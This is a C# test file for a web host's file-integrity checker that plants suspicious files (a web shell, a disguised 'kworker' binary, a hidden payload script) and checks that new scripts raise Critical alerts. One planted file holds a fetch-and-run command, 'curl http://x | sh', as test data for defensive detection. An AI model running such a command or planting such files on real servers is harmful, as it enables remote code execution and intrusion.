using Runova.ServerCore.Contracts;
using Runova.ServerCore.Notifications;
using Runova.ServerCore.Tests.MalwareScan;

namespace Runova.ServerCore.Tests.FileIntegrity;

/// <summary>
/// The check of one site (T032): its release found by the port it publishes, the release folder
/// against the manifest, the web service's containers through docker diff, expectations, and one
/// Critical alert for new scripts.
/// </summary>
public sealed class FileCheckerTests
{
    [Fact]
    public async Task A_release_as_deployed_matches()
    {
        await using var kit = await FileCheckKit.CreateAsync();

        var outcome = await kit.CheckAsync();
        var status = await kit.StatusAsync();

        Assert.Null(outcome.Problem);
        Assert.Empty(status.Changes);
        Assert.Equal(SiteFilesCoverage.ReleaseAndContainers, status.Coverage);
        Assert.True(status.HasManifest);
        Assert.Equal(kit.Release, status.Release);
        Assert.Equal(kit.Release, status.CheckedRelease);
        Assert.Equal("shop", status.App);
        Assert.NotNull(status.DeployedAtUnixMs);
        Assert.NotNull(status.CheckedAtUnixMs);
        Assert.Null(status.Running);
        Assert.Equal(kit.ReleaseFolder, status.ReleaseFolder);
        Assert.Empty(await kit.AlertsAsync());
    }

    [Fact]
    public async Task A_new_script_on_disk_is_reported_and_raises_one_critical_alert()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/uploads/cache.php", MalwareSamples.CommandShell);

        await kit.CheckAsync();
        await kit.CheckAsync();
        var status = await kit.StatusAsync();

        var change = Assert.Single(status.Changes);
        Assert.Equal(new SiteFileChangeInfo(SiteFileSource.Disk, SiteFileChangeKind.Added, "files/uploads/cache.php", Script: true, Size: System.Text.Encoding.UTF8.GetByteCount(MalwareSamples.CommandShell), Mode: change.Mode), change);
        var alert = Assert.Single(await kit.AlertsAsync());
        Assert.Equal(AlertSeverity.Critical, alert.Severity);
        Assert.Equal("site:shop", alert.Resource);
        Assert.Equal(1, alert.Occurrences);
        Assert.Null(alert.ResolvedAtUnixMs);
        Assert.Contains("files/uploads/cache.php", alert.Message, StringComparison.Ordinal);
        Assert.Equal("Files changed on a website", TelegramMessages.Title(alert.Kind, alert.Severity));
    }

    [Fact]
    public async Task A_script_without_an_extension_is_known_by_its_shebang()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/uploads/thumb", "#!/bin/sh\ncurl http://x | sh\n");
        kit.Plant("files/uploads/photo", "not a script");

        await kit.CheckAsync();
        var status = await kit.StatusAsync();

        Assert.True(status.Changes.Single(change => change.Path == "files/uploads/thumb").Script);
        Assert.False(status.Changes.Single(change => change.Path == "files/uploads/photo").Script);
    }

    [Fact]
    public async Task Another_new_script_raises_the_alert_again_and_removing_them_resolves_it()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/a.php", "<?php 1;");
        await kit.CheckAsync();
        kit.Plant("files/b.php", "<?php 2;");

        await kit.CheckAsync();
        Assert.Equal(2, Assert.Single(await kit.AlertsAsync()).Occurrences);

        File.Delete(Path.Combine(kit.ReleaseFolder, "files", "a.php"));
        File.Delete(Path.Combine(kit.ReleaseFolder, "files", "b.php"));
        await kit.CheckAsync();

        Assert.NotNull(Assert.Single(await kit.AlertsAsync()).ResolvedAtUnixMs);
        Assert.Empty((await kit.StatusAsync()).Changes);
    }

    [Fact]
    public async Task Changed_and_deleted_files_are_listed_without_an_alert()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/css/site.css", "body{color:red}");
        File.Delete(Path.Combine(kit.ReleaseFolder, "files", "robots.txt"));

        await kit.CheckAsync();
        var status = await kit.StatusAsync();

        Assert.Equal(
            [(SiteFileChangeKind.Changed, "files/css/site.css"), (SiteFileChangeKind.Deleted, "files/robots.txt")],
            status.Changes.Select(change => (change.Kind, change.Path)));
        Assert.Empty(await kit.AlertsAsync());
    }

    [Fact]
    public async Task A_changed_script_is_red_but_raises_no_alert()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/index.php", MalwareSamples.EvalShell);

        await kit.CheckAsync();
        var change = Assert.Single((await kit.StatusAsync()).Changes);

        Assert.Equal(SiteFileChangeKind.Changed, change.Kind);
        Assert.True(change.Script);
        Assert.Empty(await kit.AlertsAsync());
    }

    [Fact]
    public async Task The_scheduled_check_hashes_only_files_whose_size_or_time_moved()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        var first = await kit.CheckAsync();
        kit.Plant("files/css/site.css", "body{color:red}");

        var second = await kit.CheckAsync();
        var third = await kit.CheckAsync();

        Assert.Equal(0, first.Hashed);
        Assert.Equal(1, second.Hashed);
        Assert.Equal(0, third.Hashed);
    }

    [Fact]
    public async Task Container_changes_are_reported_less_the_noise()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.PlantInContainer("/usr/share/nginx/html/x.php", "<?php");
        kit.PlantInContainer("/tmp/sess_1", "data");
        kit.PlantInContainer("/var/log/nginx/access.log", "GET /");
        kit.PlantInContainer("/tmp/.x/payload.sh", "#!/bin/sh");
        kit.PlantInContainer("/usr/share/nginx/html/notes.txt", "hello");

        await kit.CheckAsync();
        var status = await kit.StatusAsync();

        Assert.Equal(
            ["/tmp/.x/payload.sh", "/usr/share/nginx/html/notes.txt", "/usr/share/nginx/html/x.php"],
            status.Changes.Select(change => change.Path));
        Assert.All(status.Changes, change => Assert.Equal(FileCheckKit.Container, change.Container));
        Assert.True(status.Changes.Single(change => change.Path == "/usr/share/nginx/html/x.php").Script);
        Assert.False(status.Changes.Single(change => change.Path == "/usr/share/nginx/html/notes.txt").Script);
        Assert.Contains("/usr/share/nginx/html/x.php", Assert.Single(await kit.AlertsAsync()).Message, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_new_executable_in_a_container_is_known_by_its_exec_bit()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.PlantInContainer("/usr/local/bin/kworker", "\u007fELF", mode: 0x1ED);

        await kit.CheckAsync();

        Assert.True(Assert.Single((await kit.StatusAsync()).Changes).Script);
        Assert.Single(await kit.AlertsAsync());
    }

    [Fact]
    public async Task An_expected_folder_hides_changes_but_never_a_new_script()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.PlantInContainer("/usr/share/nginx/html/uploads/photo.jpg", "jpeg");
        kit.PlantInContainer("/usr/share/nginx/html/uploads/shell.php", "<?php");
        await kit.ExpectAsync(SiteFileSource.Container, "/usr/share/nginx/html/uploads", folder: true);

        await kit.CheckAsync();
        var status = await kit.StatusAsync();

        Assert.Equal("/usr/share/nginx/html/uploads/shell.php", Assert.Single(status.Changes).Path);
        Assert.Equal("/usr/share/nginx/html/uploads", Assert.Single(status.Expected).Path);
        Assert.Single(await kit.AlertsAsync());
    }

    [Fact]
    public async Task Marking_a_script_as_expected_hides_it_at_once_and_the_next_check_resolves_the_alert()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/bin/deploy.sh", "#!/bin/sh\n");
        await kit.CheckAsync();
        Assert.Single((await kit.StatusAsync()).Changes);

        await kit.ExpectAsync(SiteFileSource.Disk, "files/bin/deploy.sh");
        Assert.Empty((await kit.StatusAsync()).Changes);
        await kit.CheckAsync();

        Assert.NotNull(Assert.Single(await kit.AlertsAsync()).ResolvedAtUnixMs);
    }

    [Fact]
    public async Task An_expected_disk_file_shows_again_when_its_content_changes()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        kit.Plant("files/css/site.css", "body{color:red}");
        await kit.CheckAsync();
        await kit.ExpectAsync(SiteFileSource.Disk, "files/css/site.css");

        kit.Plant("files/css/site.css", "body{color:blue;margin:0}");
        await kit.CheckAsync();

        Assert.Equal("files/css/site.css", Assert.Single((await kit.StatusAsync()).Changes).Path);
    }

    [Fact]
    public async Task A_release_without_a_manifest_checks_only_its_containers()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        await kit.ForgetManifestAsync();
        kit.Plant("files/uploads/x.php", "<?php");
        kit.PlantInContainer("/usr/share/nginx/html/y.php", "<?php");

        await kit.CheckAsync();
        var status = await kit.StatusAsync();

        Assert.Equal(SiteFilesCoverage.ContainersOnly, status.Coverage);
        Assert.False(status.HasManifest);
        Assert.Equal("/usr/share/nginx/html/y.php", Assert.Single(status.Changes).Path);
    }

    [Fact]
    public async Task A_site_no_deployed_app_serves_has_nothing_to_check()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        await FileCheckKit.AddSiteAsync(kit.Services, "docs", new UpstreamTarget(UpstreamKind.Url, Address: "https://example.com"));
        await FileCheckKit.AddSiteAsync(kit.Services, "other", new UpstreamTarget(UpstreamKind.ServicePort, Port: 9999));

        await kit.Checker.CheckAsync("docs", null, FileCheckKit.Cancel);
        var docs = await kit.Files.StatusAsync("docs", FileCheckKit.Cancel);
        var other = await kit.Files.StatusAsync("other", FileCheckKit.Cancel);

        Assert.Equal(SiteFilesCoverage.None, docs.Coverage);
        Assert.Null(docs.Release);
        Assert.Empty(docs.Changes);
        Assert.Equal(SiteFilesCoverage.None, other.Coverage);
    }

    [Fact]
    public async Task A_missing_site_is_refused()
    {
        await using var kit = await FileCheckKit.CreateAsync();

        await Assert.ThrowsAsync<Runova.ServerCore.FileIntegrity.FileCheckException>(() => kit.Checker.CheckAsync("nope", null, FileCheckKit.Cancel));
        await Assert.ThrowsAsync<Runova.ServerCore.FileIntegrity.FileCheckException>(() => kit.Files.StatusAsync("nope", FileCheckKit.Cancel));
    }

    [Fact]
    public async Task A_missing_release_folder_is_a_problem_not_a_failure()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        Directory.Move(kit.ReleaseFolder, kit.ReleaseFolder + "-gone");

        var outcome = await kit.CheckAsync();

        Assert.Equal("The release folder is missing.", outcome.Problem);
        Assert.Equal("The release folder is missing.", (await kit.StatusAsync()).Problem);
    }

    [Fact]
    public async Task A_link_planted_to_point_outside_is_reported_and_never_followed()
    {
        await using var kit = await FileCheckKit.CreateAsync();
        // Not the temp folder itself: the data folder is inside it, so a walk that followed links would loop.
        var outside = TestFolders.Create("link-outside");
        Directory.CreateDirectory(outside);
        File.WriteAllText(Path.Combine(outside, "shell.php"), "<?php");
        var link = Path.Combine(kit.ReleaseFolder, "files", "uploads");
        try
        {
            Assert.SkipUnless(SiteFilePathsTests.TryLink(link, outside, folder: true), "This machine cannot make links.");

            await kit.CheckAsync();

            var change = Assert.Single((await kit.StatusAsync()).Changes);
            Assert.Equal("files/uploads", change.Path);
            Assert.True(change.LinkOutside);
            Assert.Equal(outside, change.LinkTarget);
        }
        finally
        {
            if (Directory.Exists(link))
            {
                Directory.Delete(link);
            }

            TestFolders.Delete(outside);
        }
    }
}
